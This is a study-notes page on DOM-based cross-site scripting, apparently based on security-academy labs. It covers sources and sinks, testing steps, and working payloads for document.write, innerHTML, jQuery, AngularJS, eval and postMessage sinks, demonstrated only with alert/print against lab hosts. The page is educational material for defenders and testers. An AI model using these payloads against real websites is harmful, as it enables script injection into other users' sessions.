[Home](../README.md) / [All topics](README.md) / Browser attacks

# DOM-based XSS

> **In plain words:** The page's own JavaScript handles input unsafely.

**On this page:** [What it is](#what-it-is) · [How to test](#how-to-test) · [Common sinks](#common-sinks) · [Third-party libraries](#third-party-libraries) · [Reflected and stored DOM XSS](#reflected-and-stored-dom-xss) · [Web messages](#web-messages) · [Mitigation](#mitigation)

## What it is

The DOM is the browser's live model of a page, which JavaScript can read and change.

- A **source** is where the script reads input, such as `location.search`.
- A **sink** is a function that can run or display that input, such as `document.write`.

DOM XSS happens when input travels from a source to a sink without being made safe.

## How to test

You need a browser with developer tools. Burp Suite can do much of the scanning.

### HTML sinks

1. Put a random word in the source, for example in the URL.
2. Search for it with developer tools. **View source** does not show changes made by JavaScript.
3. Look at where it appears, such as inside a quoted attribute.
4. Try to break out of that place.

Browsers may URL-encode `location.search` and `location.hash`. If the value stays encoded, the attack is unlikely to work.

### JavaScript sinks

1. Find where the code reads the source.
2. Add a breakpoint in the debugger and follow the value.
3. When it reaches a sink, check its content and adjust your input.

### DOM Invader

This extension comes with Burp's built-in browser. It helps find DOM XSS, including through web messages and prototype pollution.

## Common sinks

### `document.write` with `location.search`

1. Search for a random word. It appears inside an `img src` attribute.
2. Break out with:

```html
"><svg onload=alert(1)>
```

### `document.write` inside a `select` element

1. The stock checker reads `storeId` from the URL.
2. Add this after `productId=1`:

```text
&storeId=abcd</select><img src=1 onerror=alert(1)>
```

### `innerHTML` with `location.search`

`innerHTML` does not run `script` tags or `svg onload`. Use an image error instead:

```html
<img src=1 onerror=alert(1)>
```

## Third-party libraries

### jQuery: link address

The page sets a link from the URL:

```javascript
$('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnUrl'));
```

1. Change `?returnUrl=/` to `?returnUrl=javascript:alert(document.domain)`.
2. Click **Back**. The script runs.

### jQuery: `hashchange` event

The page scrolls to the blog post named after `#` in the URL:

```javascript
$(window).on('hashchange', function(){
  var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
  if (post) post.get(0).scrollIntoView();
});
```

1. Test `window.location.hash.slice(1)` in the console to see the value it reads.
2. Put this on the exploit server. It changes the hash without any action by the victim:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

### AngularJS

When a page uses `ng-app`, AngularJS runs code inside `{{ }}`, even if angle brackets are encoded.

1. Search the page source for `ng-app`, `ng-controller`, `ng-model`, `ng-repeat`, `ng-bind` or `ng-if`.
2. Enter this in the search box:

```text
{{$on.constructor('alert(1)')()}}
```

## Reflected and stored DOM XSS

### Reflected

The server returns your input and a script on the page handles it unsafely.

1. Search for a word. It appears in a JSON response.
2. Open `searchResults.js` and see that the JSON goes into `eval()`.
3. Test special characters. Quotes are escaped, but backslashes are not.
4. Search for:

```text
\"-alert(1)}//
```

5. The response becomes:

```json
{"searchTerm":"\\"-alert(1)}//", "results":[]}
```

Your backslash cancels the one added by the app, so the quote closes the string. `}` ends the object and `//` hides the rest.

### Stored

The site uses `replace()` to encode angle brackets, but with a plain text argument it changes only the first match. Use up that match with an extra pair:

```html
<><img src=1 onerror=alert(1)>
```

## Web messages

Pages can send messages to each other with `postMessage`. A page that trusts any message can be attacked from an iframe.

### Message placed into the page

An unsafe listener uses the message content directly, for example with `eval(e.data)` or as HTML. When it is inserted as HTML, this works:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')"></iframe>
```

### Message used as a URL

```javascript
window.addEventListener('message', function(e) {
  var url = e.data;
  if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
  }
}, false);
```

- The page accepts messages from any site.
- It only checks that `http:` or `https:` appears **somewhere** in the text.
- It then opens the address.

The payload puts `http:` in a comment at the end:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
```

### Message read with `JSON.parse`

The listener reads JSON and checks its `type`. For `load-channel`, it sets the address of an iframe:

```javascript
case "load-channel":
  ACMEplayer.element.src = d.url;
  break;
```

Send a message with a script address:

```html
<iframe src=https://YOUR-LAB-ID.web-security-academy.net/ onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

## Mitigation

Use the same steps as for [XSS](19-cross-site-scripting.md). For web messages, also check the sender's origin.

---

Previous: [Cross-site scripting (XSS)](19-cross-site-scripting.md) | Next: [Content Security Policy (CSP)](21-content-security-policy.md)
